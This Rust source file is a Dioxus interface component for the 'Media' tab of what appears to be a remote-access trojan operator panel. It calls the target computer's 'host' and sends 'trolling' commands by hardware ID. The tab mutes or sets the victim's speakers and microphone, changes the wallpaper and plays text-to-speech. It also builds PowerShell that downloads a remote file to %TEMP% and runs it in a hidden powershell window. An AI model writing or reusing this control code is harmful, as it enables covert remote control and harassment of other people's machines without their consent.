use dioxus::prelude::*;
use lucide_dioxus::{Volume2, VolumeX, Play, Monitor, Info, Mic, MicOff};
use shared::models::shell::ShellType;
use shared::models::trolling::*;
use crate::auth_state::AuthState;

#[component]
pub fn MediaTab(
    hwid: String,
    volume_pct: Signal<Option<i32>>,
    is_muted: Signal<Option<bool>>,
    mic_volume_pct: Signal<Option<i32>>,
    mic_is_muted: Signal<Option<bool>>,
    audio_url: Signal<String>,
    audio_repeat: Signal<bool>,
    audio_playing: Signal<bool>,
    audio_status: Signal<String>,
    background_url: Signal<String>,
    background_status: Signal<String>,
    on_dispatch_cmd: EventHandler<(ShellType, String)>,
    last_vol_interaction: Signal<u64>,
    last_mic_interaction: Signal<u64>,
) -> Element {
    let auth = use_context::<AuthState>();
    let mut tts_text = use_signal(|| "Hello from Operator".to_string());

    let dispatch_trolling = {
        let hwid = hwid.clone();
        let auth = auth.clone();
        move |endpoint: &'static str, payload: serde_json::Value| {
            let hwid = hwid.clone();
            let auth = auth.clone();
            spawn(async move {
                let api_url = AuthState::api_url();
                if let Some(c) = auth.api_client() {
                    let _ = c.post(format!("{}/api/clients/{}/trolling/{}", api_url, hwid, endpoint))
                        .json(&payload)
                        .send()
                        .await;
                }
            });
        }
    };

    rsx! {
        h3 { class: "m-0 mb-4 text-lg font-semibold text-[var(--text-primary)] border-b border-[var(--border-subtle)] pb-2",
            "Audio & Media Configuration"
        }

        div { class: "flex flex-col gap-3",

            // Row 1: System Volume
            div { class: "flex items-center justify-between p-4 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded",
                div { class: "flex items-center gap-2.5 flex-1",
                    Volume2 { size: 18, class: "text-[var(--accent)]" }
                    span { class: "text-sm font-medium text-[var(--text-primary)] min-w-[90px]",
                        "Host Volume"
                    }
                    span {
                        class: "text-[var(--text-secondary)] cursor-help hover:text-[var(--text-primary)] transition-colors",
                        title: "Remotely adjust or completely mute the target client audio system natively.",
                        Info { size: 14 }
                    }
                    span { class: "text-xs text-[var(--text-secondary)] ml-2 min-w-[35px]",
                        if let Some(vol) = volume_pct() {
                            "{vol}%"
                        } else {
                            "Syncing..."
                        }
                    }
                    input {
                        r#type: "range",
                        min: "0",
                        max: "100",
                        value: "{volume_pct().unwrap_or(0)}",
                        disabled: "{volume_pct().is_none()}",
                        class: format!("w-[140px] h-1.5 rounded-full appearance-none outline-none {}", if volume_pct().is_none() { "cursor-not-allowed opacity-50 bg-[var(--surface-hover)]" } else { "cursor-pointer bg-[var(--border-subtle)] accent-[var(--accent)]" }),
                        oninput: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                volume_pct.set(Some(val));
                                is_muted.set(Some(false));
                                last_vol_interaction.set(chrono::Utc::now().timestamp_millis() as u64);
                            }
                        },
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |e| {
                                if let Ok(val) = e.value().parse::<i32>() {
                                    let req = VolumeRequest { level: val, mute: is_muted().unwrap_or(false) };
                                    dt("volume", serde_json::to_value(req).unwrap());
                                }
                            }
                        },
                    }
                }
                button {
                    disabled: "{is_muted().is_none()}",
                    class: format!(
                        "flex items-center gap-1.5 px-3 py-1.5 rounded text-xs font-semibold transition-colors border cursor-pointer {}",
                        if is_muted().is_none() {
                            "bg-[var(--surface-hover)] text-[var(--text-secondary)] border-transparent opacity-50 !cursor-not-allowed".to_string()
                        } else if is_muted().unwrap_or(false) {
                            "bg-red-500/10 text-red-400 border-red-500/20 hover:bg-red-500/20".to_string()
                        } else {
                            "bg-[var(--surface-hover)] text-[var(--text-secondary)] border-[var(--border-subtle)] hover:text-[var(--text-primary)] hover:border-[var(--text-secondary)]".to_string()
                        },
                    ),
                    onclick: {
                        let dt = dispatch_trolling.clone();
                        move |_| {
                            if let Some(muted) = is_muted() {
                                let next_val = !muted;
                                is_muted.set(Some(next_val));
                                let req = VolumeRequest { level: volume_pct().unwrap_or(0), mute: next_val };
                                dt("volume", serde_json::to_value(req).unwrap());
                            }
                        }
                    },
                    VolumeX { size: 14 }
                    if is_muted().unwrap_or(false) {
                        "MUTED"
                    } else {
                        "MUTE"
                    }
                }
            }

            // Row 1b: Microphone Volume & Mute
            div { class: "flex items-center justify-between p-4 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded",
                div { class: "flex items-center gap-2.5 flex-1",
                    Mic { size: 18, class: "text-[var(--accent)]" }
                    span { class: "text-sm font-medium text-[var(--text-primary)] min-w-[90px]",
                        "Host Mic"
                    }
                    span {
                        class: "text-[var(--text-secondary)] cursor-help hover:text-[var(--text-primary)] transition-colors",
                        title: "Remotely adjust or completely mute/silence the target client microphone input natively.",
                        Info { size: 14 }
                    }
                    span { class: "text-xs text-[var(--text-secondary)] ml-2 min-w-[35px]",
                        if let Some(vol) = mic_volume_pct() {
                            "{vol}%"
                        } else {
                            "Syncing..."
                        }
                    }
                    input {
                        r#type: "range",
                        min: "0",
                        max: "100",
                        value: "{mic_volume_pct().unwrap_or(0)}",
                        disabled: "{mic_volume_pct().is_none()}",
                        class: format!("w-[140px] h-1.5 rounded-full appearance-none outline-none {}", if mic_volume_pct().is_none() { "cursor-not-allowed opacity-50 bg-[var(--surface-hover)]" } else { "cursor-pointer bg-[var(--border-subtle)] accent-[var(--accent)]" }),
                        oninput: move |e| {
                            if let Ok(val) = e.value().parse::<i32>() {
                                mic_volume_pct.set(Some(val));
                                mic_is_muted.set(Some(false));
                                last_mic_interaction.set(chrono::Utc::now().timestamp_millis() as u64);
                            }
                        },
                        onchange: {
                            let dt = dispatch_trolling.clone();
                            move |e| {
                                if let Ok(val) = e.value().parse::<i32>() {
                                    let req = MicRequest { level: val, mute: mic_is_muted().unwrap_or(false) };
                                    dt("mic", serde_json::to_value(req).unwrap());
                                }
                            }
                        },
                    }
                }
                button {
                    disabled: "{mic_is_muted().is_none()}",
                    class: format!(
                        "flex items-center gap-1.5 px-3 py-1.5 rounded text-xs font-semibold transition-colors border cursor-pointer {}",
                        if mic_is_muted().is_none() {
                            "bg-[var(--surface-hover)] text-[var(--text-secondary)] border-transparent opacity-50 !cursor-not-allowed".to_string()
                        } else if mic_is_muted().unwrap_or(false) {
                            "bg-red-500/10 text-red-400 border-red-500/20 hover:bg-red-500/20".to_string()
                        } else {
                            "bg-[var(--surface-hover)] text-[var(--text-secondary)] border-[var(--border-subtle)] hover:text-[var(--text-primary)] hover:border-[var(--text-secondary)]".to_string()
                        },
                    ),
                    onclick: {
                        let dt = dispatch_trolling.clone();
                        move |_| {
                            if let Some(muted) = mic_is_muted() {
                                let next_val = !muted;
                                mic_is_muted.set(Some(next_val));
                                let req = MicRequest { level: mic_volume_pct().unwrap_or(0), mute: next_val };
                                dt("mic", serde_json::to_value(req).unwrap());
                            }
                        }
                    },
                    if mic_is_muted().unwrap_or(false) {
                        MicOff { size: 14 }
                    } else {
                        Mic { size: 14 }
                    }
                    if mic_is_muted().unwrap_or(false) { "MUTED" } else { "MUTE" }
                }
            }

            // Row 2: Sound Playback
            div { class: "flex flex-col gap-3 p-4 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded",
                div { class: "flex items-center justify-between",
                    div { class: "flex items-center gap-2.5",
                        Volume2 { size: 18, class: "text-[var(--accent)]" }
                        span { class: "text-sm font-medium text-[var(--text-primary)]",
                            "Sound Playback Trigger"
                        }
                        span {
                            class: "text-[var(--text-secondary)] cursor-help hover:text-[var(--text-primary)] transition-colors",
                            title: "Stream and play a public audio file (WAV/MP3) on target host speakers.",
                            Info { size: 14 }
                        }
                    }
                    div { class: "flex items-center gap-3",
                        div { class: "flex items-center gap-2",
                            label { class: "switch-container",
                                input {
                                    r#type: "checkbox",
                                    id: "audio_loop_opt",
                                    class: "switch-input",
                                    checked: audio_repeat(),
                                    onchange: move |_| audio_repeat.set(!audio_repeat()),
                                }
                                span { class: "switch-track",
                                    span { class: "switch-thumb" }
                                }
                            }
                            label {
                                r#for: "audio_loop_opt",
                                class: "text-xs text-[var(--text-secondary)] cursor-pointer select-none hover:text-[var(--text-primary)]",
                                "Repeat"
                            }
                        }
                        if audio_status() != "Stopped" {
                            span { class: "text-[11px] font-semibold px-2 py-0.5 rounded bg-[var(--accent)]/10 text-[var(--accent)] border border-[var(--accent)]/20 animate-pulse mr-1",
                                "{audio_status}"
                            }
                        }
                        button {
                            class: format!(
                                "flex items-center gap-1.5 px-3 py-1.5 rounded text-xs font-semibold transition-colors border cursor-pointer {}",
                                if audio_playing() {
                                    "bg-red-500/10 hover:bg-red-500/20 text-red-400 border-red-500/20"
                                } else {
                                    "bg-[var(--accent)]/10 hover:bg-[var(--accent)] hover:text-white text-[var(--accent)] border-[var(--accent)]/30 hover:border-transparent"
                                },
                            ),
                            onclick: move |_| {
                                let next_val = !audio_playing();
                                audio_playing.set(next_val);
                                if next_val {
                                    audio_status.set("Downloading...".to_string());
                                    let url = audio_url();
                                    let repeat = if audio_repeat() { "true" } else { "false" };
                                    
                                    let cmd = format!(
                                        r#"Write-Output 'CUMSTER_AUDIO_STATUS:Downloading'; $url = '{}'; $temp = Join-Path $env:TEMP 'cumster_sound.wav'; try {{ [System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri $url -OutFile $temp -ErrorAction Stop; Write-Output 'CUMSTER_AUDIO_STATUS:Playing'; $innerCmd = '[void](\"CumsterSound\"); $p = New-Object System.Media.SoundPlayer; $p.SoundLocation = \"' + $temp + '\"'; if ('{}' -eq 'true') {{ $innerCmd += '; $p.PlayLooping(); while ($true) {{ Start-Sleep -Seconds 1 }}' }} else {{ $innerCmd += '; $p.PlaySync()' }}; $arguments = '-STA -NoProfile -NonInteractive -WindowStyle Hidden -Command \"' + $innerCmd + '\"'; $w = New-Object -ComObject WScript.Shell; $w.Run('powershell.exe ' + $arguments, 0, $false); }} catch {{ Write-Output 'CUMSTER_AUDIO_STATUS:Error'; }}"#,
                                        url,
                                        repeat
                                    );
                                    on_dispatch_cmd.call((ShellType::Powershell, cmd));
                                } else {
                                    audio_status.set("Stopped".to_string());
                                    let cmd = "(Get-CimInstance Win32_Process -Filter \"Name = 'powershell.exe'\" -ErrorAction SilentlyContinue) | Where-Object { $_.CommandLine -like '*CumsterSound*' } | ForEach-Object { Stop-Process -Id $_.ProcessId -Force -ErrorAction SilentlyContinue }";
                                    on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                                }
                            },
                            Play { size: 14 }
                            if audio_playing() {
                                "Stop Play"
                            } else {
                                "Play Sound"
                            }
                        }
                    }
                }
                div { class: "flex",
                    input {
                        r#type: "text",
                        class: "flex-1 bg-[rgba(0,0,0,0.2)] border border-[var(--border-subtle)] focus:border-[var(--accent)] rounded px-3 py-1.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-secondary)] outline-none transition-colors",
                        placeholder: "Input public audio WAV/MP3 URL...",
                        value: "{audio_url}",
                        oninput: move |e| audio_url.set(e.value()),
                    }
                }
            }

            // Row 3: Wallpaper changer
            div { class: "flex flex-col gap-3 p-4 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded",
                div { class: "flex items-center justify-between",
                    div { class: "flex items-center gap-2.5",
                        Monitor { size: 18, class: "text-[var(--accent)]" }
                        span { class: "text-sm font-medium text-[var(--text-primary)]",
                            "Desktop Wallpaper Changer"
                        }
                        span {
                            class: "text-[var(--text-secondary)] cursor-help hover:text-[var(--text-primary)] transition-colors",
                            title: "Remotely get, set or wipe the target desktop wallpaper background natively.",
                            Info { size: 14 }
                        }
                        span { class: "text-[10px] text-[var(--text-secondary)] ml-2 font-mono max-w-[180px] overflow-hidden text-ellipsis whitespace-nowrap",
                            "({background_status})"
                        }
                    }
                    div { class: "flex gap-2",
                        button {
                            class: "px-3 py-1.5 rounded bg-[var(--surface-hover)] hover:bg-[var(--surface-hover-dark)] text-[var(--text-secondary)] hover:text-[var(--text-primary)] text-xs font-semibold transition-colors border border-[var(--border-subtle)] cursor-pointer",
                            onclick: move |_| {
                                background_status.set("Getting Current Wallpaper...".to_string());
                                let cmd = "Get-ItemProperty -Path 'HKCU:\\Control Panel\\Desktop\\' -Name Wallpaper | Select-Object -ExpandProperty Wallpaper";
                                on_dispatch_cmd.call((ShellType::Powershell, cmd.to_string()));
                            },
                            "Get Current"
                        }
                        button {
                            class: "px-3 py-1.5 rounded bg-[var(--accent)]/10 hover:bg-[var(--accent)] hover:text-white text-[var(--accent)] text-xs font-semibold transition-colors border border-[var(--accent)]/30 hover:border-transparent cursor-pointer",
                            onclick: {
                                let dt = dispatch_trolling.clone();
                                move |_| {
                                    background_status.set("Downloading & setting wallpaper natively...".to_string());
                                    let req = WallpaperRequest { url: background_url(), action: "set".to_string() };
                                    dt("wallpaper", serde_json::to_value(req).unwrap());
                                }
                            },
                            "Set Wallpaper"
                        }
                        button {
                            class: "px-3 py-1.5 rounded bg-red-500/10 hover:bg-red-500/20 text-red-400 text-xs font-semibold transition-colors border border-red-500/20 cursor-pointer",
                            onclick: {
                                let dt = dispatch_trolling.clone();
                                move |_| {
                                    background_status.set("Removing wallpaper natively...".to_string());
                                    let req = WallpaperRequest { url: "".to_string(), action: "remove".to_string() };
                                    dt("wallpaper", serde_json::to_value(req).unwrap());
                                }
                            },
                            "Remove"
                        }
                    }
                }
                div { class: "flex",
                    input {
                        r#type: "text",
                        class: "flex-1 bg-[rgba(0,0,0,0.2)] border border-[var(--border-subtle)] focus:border-[var(--accent)] rounded px-3 py-1.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-secondary)] outline-none transition-colors",
                        placeholder: "Input public image URL (JPG/PNG)...",
                        value: "{background_url}",
                        oninput: move |e| background_url.set(e.value()),
                    }
                }
            }

            // Row 4: Text-To-Speech (TTS) Voice Trigger
            div { class: "flex flex-col gap-3 p-4 bg-[var(--surface-glass)] border border-[var(--border-subtle)] rounded",
                div { class: "flex items-center justify-between",
                    div { class: "flex items-center gap-2.5",
                        Volume2 { size: 18, class: "text-[var(--accent)]" }
                        span { class: "text-sm font-medium text-[var(--text-primary)]",
                            "Text-To-Speech Voice"
                        }
                        span {
                            class: "text-[var(--text-secondary)] cursor-help hover:text-[var(--text-primary)] transition-colors",
                            title: "Remotely make the target system read a custom message aloud using native Windows SAPI.",
                            Info { size: 14 }
                        }
                    }
                    button {
                        class: "px-4 py-1.5 rounded bg-[var(--accent)]/10 hover:bg-[var(--accent)] hover:text-white text-[var(--accent)] text-xs font-semibold transition-colors border border-[var(--accent)]/30 hover:border-transparent cursor-pointer",
                        onclick: {
                            let dt = dispatch_trolling.clone();
                            move |_| {
                                let req = TtsRequest { text: tts_text() };
                                dt("tts", serde_json::to_value(req).unwrap());
                            }
                        },
                        "Speak"
                    }
                }
                div { class: "flex",
                    input {
                        r#type: "text",
                        class: "flex-1 bg-[rgba(0,0,0,0.2)] border border-[var(--border-subtle)] focus:border-[var(--accent)] rounded px-3 py-1.5 text-xs text-[var(--text-primary)] placeholder:text-[var(--text-secondary)] outline-none transition-colors",
                        placeholder: "Type a message for target to speak aloud...",
                        value: "{tts_text}",
                        oninput: move |e| tts_text.set(e.value()),
                    }
                }
            }
        }
    }
}
